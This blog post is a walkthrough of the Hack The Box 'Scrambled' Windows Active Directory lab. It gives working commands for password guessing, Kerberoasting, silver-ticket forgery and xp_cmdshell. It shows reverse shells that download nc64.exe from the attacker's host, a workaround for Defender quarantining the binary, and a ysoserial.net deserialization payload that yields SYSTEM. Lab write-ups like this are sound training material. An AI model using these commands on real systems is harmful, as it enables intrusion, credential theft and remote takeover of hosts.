# Scrambled HTB Walkthrough

**Ahmad Hanafiah (7anF) — December 21, 2026**

![You have solved Scrambled](images/scrambled/27-solved.png)

Welcome to another Hack the Box exercise. In this walkthrough I've documented how I owned the **Scrambled** machine, a medium-difficulty Windows box that turned out to be one of the most enjoyable Active Directory challenges I've done in a while. If you're new to this blog, stick around — I go through every step the way I actually did it, the dead ends and the "wait, why isn't this working" moments included, because honestly that's where the real learning happens.

## About the Machine

Scrambled is a medium Windows machine built entirely around Active Directory, and its whole personality comes from one line on the company's intranet: NTLM authentication has been disabled across the network. That single decision changes everything. No pass-the-hash, no NTLM relay, no throwing a password hash at SMB — if you want to authenticate to anything, you have to speak pure Kerberos the whole way through. It's a fantastic forcing function that makes you actually understand tickets instead of letting a tool handle them for you.

The chain itself is a beautiful sequence. The website leaks two usernames and tells me that password resets just set your password equal to your username, which gets me in as `ksimpson`. From there I Kerberoast the domain, crack the SQL service account, and forge a **silver ticket** to log into MSSQL as a sysadmin without the domain controller ever being involved. The SQL server gives me command execution as `sqlsvc`, and a credential sitting in a database table hands me the `MiscSvc` account. That account leads to a custom in-house .NET application whose server component deserializes data with `BinaryFormatter` — the classic insecure deserialization bug — and exploiting it with a ysoserial.net gadget drops me a shell as **NT AUTHORITY\SYSTEM**. Overall, Scrambled is a brilliant lesson in Kerberos-only tradecraft, credential hygiene, and just how dangerous a single `BinaryFormatter` call can be in a production app.

## Reconnaissance

As always, I started by firing an Nmap service scan at the target, which was sitting at `10.129.103.157`:

```bash
nmap -sC -sV -oA nmap/Scrambled 10.129.103.157
```

```
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-20 23:46 -0500
Nmap scan report for 10.129.103.157
Host is up (0.14s latency).
Not shown: 986 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: Scramble Corp Intranet
|_http-server-header: Microsoft-IIS/10.0
| http-methods:
|_  Potentially risky methods: TRACE
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-21 04:47:53Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: scrm.local, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC1.scrm.local
| Not valid before: 2024-09-04T11:14:45
|_Not valid after:  2121-06-08T22:39:53
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: scrm.local, Site: Default-First-Site-Name)
1433/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: scrm.local, Site: Default-First-Site-Name)
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: scrm.local, Site: Default-First-Site-Name)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC1; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2026-12-21T04:48:35
|_  start_date: N/A
|_clock-skew: mean: 56s, deviation: 0s, median: 56s
```

![Nmap scan of the Scrambled domain controller](images/scrambled/01-nmap.png)

The port spread is a textbook domain controller — DNS, Kerberos, LDAP, the global catalog, kpasswd — and the LDAP and certificate banners handed me the names straight away: the host is **`DC1.scrm.local`** and the domain is **`scrm.local`**. Two extra things stood out that would matter later: a **Microsoft SQL Server 2019** instance on 1433, and an IIS web server on 80 titled "Scramble Corp Intranet." WinRM was also open on 5985. I made a note of the SQL server — service accounts and SQL go hand in hand — and went to look at the website.

The intranet had a news section, and the very first announcement told me exactly what kind of box this was going to be:

![Intranet notice announcing NTLM has been disabled](images/scrambled/02-web-ntlm-disabled.png)

> 04/09/2021: Due to the security breach last month we have now disabled all NTLM authentication on our network. This may cause problems for some of the programs you use so please be patient while we work to resolve any issues.

That's the whole box in one sentence. With NTLM switched off network-wide, every classic Windows attack that leans on NTLM — pass-the-hash, relaying, spraying hashes at SMB — is off the table. Everything from here has to go through Kerberos. Good to know before I wasted an hour wondering why my tools were failing.

Digging through the rest of the site, the support page gave me an email address and, more usefully, a couple of usernames to work with — `support@scramblecorp.com`, and an IT walkthrough that referenced the user `ksimpson`:

![Support page referencing ksimpson](images/scrambled/03-web-email.png)

Then the password-reset page gave me the key that ties it all together:

![Password reset policy on the intranet](images/scrambled/04-web-password-reset.png)

> Our self service password reset system will be up and running soon but in the meantime please call the IT support line and we will reset your password. If no one is available please leave a message stating your username and we will reset your password to be the same as the username.

So the help desk resets passwords to match the username. That means if `ksimpson` ever had a reset and never changed it, his password is literally `ksimpson`. I now had a username and a very good password guess — I just needed a way to test them that didn't rely on NTLM.

Before anything Kerberos, I set up name resolution and let NetExec write the hosts entry for me:

```bash
nxc smb 10.129.103.157 --generate-hosts-file /etc/hosts
```

```
SMB         10.129.103.157  445    DC1              [*]  x64 (name:DC1) (domain:scrm.local) (signing:True) (SMBv1:None) (NTLM:False)
```

![NetExec confirming NTLM is disabled](images/scrambled/05-generate-hosts.png)

There it is again, confirmed from the wire this time: **`NTLM:False`**. The hosts file ended up mapping the IP to `DC1.scrm.local`, `scrm.local`, and `DC1`, which I'd need so Kerberos could resolve service names properly. One other thing worth keeping an eye on from the Nmap output was the 56-second clock skew — well within Kerberos's five-minute tolerance for now, but the kind of thing that bites you later, so I kept `ntpdate` handy.

## Foothold — authenticating as ksimpson

Since NTLM was gone, I reached for **kerbrute**, which validates usernames and passwords purely through Kerberos pre-authentication — exactly the tool for a network like this. First I confirmed the usernames were real:

```bash
kerbrute userenum -d scrm.local --dc 10.129.103.157 users.txt
```

```
2026/12/21 00:03:32 >  [+] VALID USERNAME:       ksimpson@scrm.local
2026/12/21 00:03:32 >  Done! Tested 2 usernames (1 valid) in 0.142 seconds
```

![kerbrute validating the ksimpson username](images/scrambled/06-kerbrute-userenum.png)

`ksimpson` is a real account. Now to test my theory that his password was never changed from the help-desk default. I used kerbrute's `bruteuser` with the username itself as the password:

```bash
kerbrute bruteuser users.txt ksimpson -d scrm.local --dc 10.129.103.157
```

```
2026/12/21 00:06:11 >  [+] VALID LOGIN:  ksimpson@scrm.local:ksimpson
2026/12/21 00:06:11 >  Done! Tested 2 logins (1 successes) in 0.578 seconds
```

![kerbrute confirming ksimpson:ksimpson is valid](images/scrambled/07-kerbrute-bruteuser.png)

And there it is — **`ksimpson:ksimpson`**. The password really was just the username, exactly as the reset page described. I had my first valid domain account. It's a low-privilege user and doesn't get me a shell, but in Active Directory a single valid account is usually all you need to start pulling the environment apart.

## Kerberoasting the SQL service account

Because everything here is Kerberos-only, the clean way to work is to request a ticket-granting ticket once, save it, and then point every tool at that ticket. I grabbed a TGT for ksimpson:

```bash
impacket-getTGT scrm.local/ksimpson:ksimpson -dc-ip 10.129.103.157
export KRB5CCNAME=ksimpson.ccache
klist
```

```
[*] Saving ticket in ksimpson.ccache

Ticket cache: FILE:ksimpson.ccache
Default principal: ksimpson@SCRM.LOCAL

Valid starting       Expires              Service principal
12/21/2026 00:08:47  12/21/2026 10:08:47  krbtgt/SCRM.LOCAL@SCRM.LOCAL
```

![Requesting and caching a TGT for ksimpson](images/scrambled/08-gettgt.png)

With that ticket cached, I went straight for Kerberoasting. Any authenticated user can request service tickets for accounts that have a Service Principal Name, and those tickets are encrypted with the service account's password hash — meaning I can crack them offline. Given the SQL server on 1433, I had a strong feeling a SQL service account would turn up:

```bash
impacket-GetUserSPNs -k -no-pass -dc-host dc1.scrm.local scrm.local/ksimpson -request
```

```
ServicePrincipalName          Name    MemberOf  PasswordLastSet             Delegation
----------------------------  ------  --------  --------------------------  ----------
MSSQLSvc/dc1.scrm.local:1433  sqlsvc            2021-11-03 12:32:02.351452
MSSQLSvc/dc1.scrm.local       sqlsvc            2021-11-03 12:32:02.351452

$krb5tgs$23$*sqlsvc$SCRM.LOCAL$scrm.local/sqlsvc*$98f0f9dba029e1dd62b780fc55935cc2$80134b8335bc7fe...
```

![Kerberoasting returns the sqlsvc ticket](images/scrambled/09-getuserspns.png)

There's the **`sqlsvc`** account with its `MSSQLSvc` SPN, and I got its Kerberoastable hash. I dropped it into a file and set hashcat loose with rockyou:

```bash
hashcat -m 13100 sqlsvc.hash /usr/share/wordlists/rockyou.txt
```

![Running hashcat against the Kerberoast hash](images/scrambled/10-hashcat-cmd.png)

It fell in about three seconds:

```
$krb5tgs$23$*sqlsvc$SCRM.LOCAL$scrm.local/sqlsvc*...eb88f4:Pegasus60
Status...........: Cracked
```

![hashcat cracking sqlsvc to Pegasus60](images/scrambled/11-hashcat-cracked.png)

**`sqlsvc:Pegasus60`**. Now things get interesting, because this is where the NTLM-disabled constraint really shapes the attack.

## Forging a silver ticket into MSSQL

Here's the catch: I have the SQL service account's password, but I can't just log into MSSQL with it over NTLM — that's disabled. And even if I could, `sqlsvc` isn't necessarily a sysadmin. So instead of asking the domain controller for anything, I forged a **silver ticket**: a service ticket for the `MSSQLSvc` SPN, built entirely offline and signed with the service account's own hash, impersonating the `Administrator` account. Because the SQL service validates the ticket with its own key, it sees "Administrator" and grants me sysadmin — and the KDC and NTLM never enter the picture.

First I turned the cracked password into an NT hash, since the ticket forger wants the hash:

```bash
python3 -c 'import hashlib; print(hashlib.new("md4","Pegasus60".encode("utf-16le")).hexdigest())'
# b999a16500b87d17ec7f2e2a68778f05
```

![Computing the NT hash of Pegasus60](images/scrambled/12-md4-hash.png)

Then I grabbed the domain SID, which the silver ticket needs:

```bash
impacket-lookupsid -k -no-pass scrm.local/ksimpson@dc1.scrm.local | grep "Domain SID"
# Domain SID is: S-1-5-21-2743207045-1827831105-2542523200
```

![Pulling the domain SID](images/scrambled/13-lookupsid.png)

With the hash and the SID, I forged the ticket for the MSSQL SPN as `Administrator`:

```bash
impacket-ticketer -nthash b999a16500b87d17ec7f2e2a68778f05 \
  -domain-sid S-1-5-21-2743207045-1827831105-2542523200 \
  -domain scrm.local -spn MSSQLSvc/dc1.scrm.local Administrator
```

```
[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for scrm.local/Administrator
[*] Signing/Encrypting final ticket
[*] Saving ticket in Administrator.ccache
```

![Forging the silver ticket with ticketer](images/scrambled/14-ticketer.png)

I loaded the forged ticket and checked it — a service ticket for `MSSQLSvc/dc1.scrm.local`, principal `Administrator`, valid for the next ten years:

```bash
export KRB5CCNAME=Administrator.ccache
klist
```

```
Ticket cache: FILE:Administrator.ccache
Default principal: Administrator@SCRM.LOCAL

Valid starting       Expires              Service principal
12/21/2026 00:20:15  12/18/2036 00:20:15  MSSQLSvc/dc1.scrm.local@SCRM.LOCAL
```

![Silver ticket loaded as Administrator](images/scrambled/15-klist-silver.png)

Then I connected to MSSQL over Kerberos with the forged ticket — no password, just `-k` and the hostname:

```bash
impacket-mssqlclient -k dc1.scrm.local
```

```
[*] Encryption required, switching to TLS
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
SQL (SCRM\administrator  dbo@master)>
```

I was in as `SCRM\administrator`. Being sysadmin, I enabled command execution through `xp_cmdshell` and tested it:

```sql
enable_xp_cmdshell
RECONFIGURE
xp_cmdshell whoami
```

```
output
-----------
scrm\sqlsvc
NULL
```

That `whoami` returning **`scrm\sqlsvc`** is code execution on the domain controller as the SQL service account. My foothold. From that shell I had a look at the SMB shares to get the lay of the land:

![Listing the SMB shares from the SQL shell](images/scrambled/16-mssql-shares.png)

There were a few non-default shares — `HR`, `IT`, `Public`, `Sales` — which I'd come back to. First, though, I wanted a proper interactive shell instead of running one command at a time through SQL. I staged `nc64.exe` on my Kali box and served it over HTTP:

![Staging nc64.exe over HTTP](images/scrambled/19-nc-staging.png)

Then pulled it down and fired it back through `xp_cmdshell`:

```sql
xp_cmdshell powershell -c "wget http://10.10.14.116/nc64.exe -OutFile C:\Windows\Temp\nc.exe"
xp_cmdshell C:\Windows\Temp\nc.exe -e powershell.exe 10.10.14.116 4444
```

![Catching a reverse shell as sqlsvc](images/scrambled/18-xpcmdshell-nc.png)

That gave me a stable PowerShell session as `sqlsvc`.

## From sqlsvc to MiscSvc — a credential in the database

As sysadmin I could see more than the default databases, so I listed them and found a custom one called `ScrambleHR`:

```sql
SELECT name FROM sys.databases
```

```
master
tempdb
model
msdb
ScrambleHR
```

![Enumerating the databases, finding ScrambleHR](images/scrambled/17-mssql-databases.png)

A custom HR database is exactly the kind of place people leave credentials, so I switched to it and listed its tables:

```sql
use ScrambleHR;
select * from information_schema.tables;
```

```
TABLE_CATALOG   TABLE_SCHEMA   TABLE_NAME
ScrambleHR      dbo            Employees
ScrambleHR      dbo            UserImport
ScrambleHR      dbo            Timesheets
```

`UserImport` sounded promising — things that import users usually need credentials to do it. I dumped it:

```sql
select * from UserImport;
```

```
LdapUser   LdapPwd             LdapDomain   RefreshInterval   IncludeGroups
--------   -----------------   ----------   ---------------   -------------
MiscSvc    ScrambledEggs9900   scrm.local                90               0
```

![UserImport table leaking MiscSvc credentials](images/scrambled/20-userimport-creds.png)

There it was — **`MiscSvc:ScrambledEggs9900`**, sitting in plaintext in a database column. A second service account, handed to me for free.

Now, with NTLM disabled I couldn't just log in with those creds the easy way. But I was already sitting on the box as `sqlsvc`, and from *on* the machine, Kerberos handles authentication for `Invoke-Command` just fine — so I could use PowerShell remoting locally to pivot to `MiscSvc` without NTLM ever getting in the way:

```powershell
$pswd = ConvertTo-SecureString "ScrambledEggs9900" -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential('scrm\MiscSvc', $pswd)
Invoke-Command -ComputerName dc1 -Credential $cred -ScriptBlock { C:\Windows\Temp\nc.exe -e powershell.exe 10.10.14.116 6666 }
```

That landed me a shell as `MiscSvc`, and the user flag was waiting on its desktop:

```powershell
cd C:\Users\miscsvc\Desktop
ls
```

![User flag on the MiscSvc desktop](images/scrambled/21-user-flag.png)

**User flag captured.** On to root.

## Privilege escalation — .NET insecure deserialization

The first thing I did as `MiscSvc` was check my privileges, hoping for something like `SeImpersonatePrivilege` that would let me potato my way to SYSTEM:

```powershell
whoami /priv
```

```
Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

No `SeImpersonate`, so no quick token-impersonation shortcut. That meant the path to root was the in-house application I'd glimpsed in those shares. I went hunting and found it in the `IT` share:

```powershell
PS C:\Shares\IT\Apps\Sales Order Client> ls

Mode   LastWriteTime        Length Name
----   -------------        ------ ----
-a---- 05/11/2021  20:52     86528 ScrambleClient.exe
-a---- 05/11/2021  20:52     19456 ScrambleLib.dll
```

![The ScrambleClient application binaries](images/scrambled/22-scramblelib-binaries.png)

A compiled .NET client and its library. I pulled both back to Kali over SMB using ksimpson's Kerberos ticket (a real TGT works for the CIFS service, unlike my SPN-scoped silver ticket):

```bash
export KRB5CCNAME=ksimpson.ccache
impacket-smbclient -k dc1.scrm.local
# use IT  →  cd Apps\Sales Order Client  →  get ScrambleClient.exe  →  get ScrambleLib.dll
```

Decompiling `ScrambleLib.dll` showed how the client talks to its server. The client connects to a service on TCP **4411**, and messages are sent as commands — the interesting one being `UPLOAD_ORDER;` followed by a base64 blob. And when I looked at how that blob is produced, the vulnerability jumped out:

```csharp
public string SerializeToBase64()
{
    BinaryFormatter binaryFormatter = new BinaryFormatter();
    Log.Write("Binary formatter init successful");
    string result;
    using (MemoryStream memoryStream = new MemoryStream())
    {
        binaryFormatter.Serialize(memoryStream, this);
        result = Convert.ToBase64String(memoryStream.ToArray());
    }
    return result;
}
```

The application serializes its order objects with **`BinaryFormatter`**, which means the server on the other end *deserializes* them the same way — and `BinaryFormatter.Deserialize()` on attacker-controlled data is the textbook .NET insecure-deserialization RCE. It'll happily reconstruct any object type you hand it, including a malicious gadget chain. So the plan was simple: build a gadget with ysoserial.net, base64 it, prepend `UPLOAD_ORDER;`, and send it to port 4411.

### Building the payload (and a Defender detour)

Generating the gadget on Kali under mono gave me grief — gadgets serialized by mono carry mono's assembly versions and often fail to deserialize on a real Windows .NET target — so I did it on a Windows VM with a prebuilt `ysoserial.exe` instead:

![Generating the serialized gadget with ysoserial.net](images/scrambled/23-ysoserial-gadget.png)

Then came the real fight: **Windows Defender**. Every time I downloaded `nc64.exe` into `C:\Windows\Temp`, the HTTP request completed with a 200 on my side, but the file was gone the instant it hit disk — real-time protection was quarantining it on write:

![Defender quarantining nc64.exe on write](images/scrambled/24-defender-eats-nc.png)

The location, not the content, turned out to be part of the trigger. Dropping the binary into `MiscSvc`'s own `Documents` folder let it survive:

```powershell
iwr http://10.10.14.116/nc64.exe -OutFile "nc64.exe"
# C:\Users\miscsvc\Documents\nc64.exe  — survives
```

The other lesson learned the hard way: the `TypeConfuseDelegate` gadget did nothing on this target. Switching to the **`WindowsIdentity`** gadget was what finally fired. So I generated the payload pointing at the surviving `nc64.exe`:

```powershell
.\ysoserial.exe -f BinaryFormatter -g WindowsIdentity -o base64 -c "C:\Users\miscsvc\Documents\nc64.exe -e cmd.exe 10.10.14.116 6666"
```

### Firing it at the server

With a listener ready on 6666, I piped the `UPLOAD_ORDER;` command plus the base64 gadget straight into the service on 4411:

```bash
(echo -n "UPLOAD_ORDER;"; cat gadget.b64) | nc 10.129.103.157 4411
```

The server greeted me with its banner, accepted the upload, and then threw what looks like an error:

```
SCRAMBLECORP_ORDERS_V1.0.3;
UPLOAD_ORDER;AAEAAAD/////AQAAAAAAAAAE...
ERROR_GENERAL;Error deserializing sales order: Exception has been thrown by the target of an invocation.
```

![Sending the UPLOAD_ORDER payload to port 4411](images/scrambled/25-upload-order-fired.png)

That `ERROR_GENERAL;Error deserializing sales order` isn't a failure — it's the **success signal**. With the `WindowsIdentity` gadget, my command executes *during* deserialization, and once `nc` fires the object graph can't finish rebuilding, so the server politely reports a deserialization error. By the time it printed that line, my shell had already called back — as SYSTEM:

```
C:\Windows\system32>whoami
nt authority\system
```

![SYSTEM shell caught on the listener](images/scrambled/26-system-shell.png)

**NT AUTHORITY\SYSTEM.** The ScrambleServer process runs with full privileges, so deserializing my gadget inside it handed me the keys to the whole box. From there, the root flag was a `type` away:

```cmd
type C:\Users\Administrator\Desktop\root.txt
```

Scrambled: owned. 🏁

## Wrapping up

Looking back, Scrambled is one of those boxes that rewards you for understanding *why* things work rather than just running tools. The disabled-NTLM gimmick forces you to live entirely in Kerberos — requesting TGTs, Kerberoasting, and forging a silver ticket — and if you don't internalize that early you'll spend ages wondering why your perfectly valid credentials keep getting rejected. Then it pivots into a completely different skill set: reading a company's own .NET application, spotting an insecure `BinaryFormatter`, and weaponizing it with ysoserial.net. Add the real-world speed bumps of Windows Defender eating your payloads and a gadget that just silently doesn't work until you pick the right one, and you come out the other side having actually learned something.

The defensive takeaways write themselves: don't reset passwords to match usernames, don't leave service-account credentials sitting in database tables, use managed service accounts with strong passwords so Kerberoasting goes nowhere, and never, ever deserialize untrusted input with `BinaryFormatter` — Microsoft themselves have deprecated it for exactly this reason.

Thanks for reading, and I hope this makes your own run at Scrambled a little smoother. Happy hacking!

If you want to follow more of my work or reach out, you can find me here:

- **GitHub:** [github.com/7anF](https://github.com/7anF)
- **LinkedIn:** [linkedin.com/in/ahmad-hanafiah](https://www.linkedin.com/in/ahmad-hanafiah)

*— 7anF*
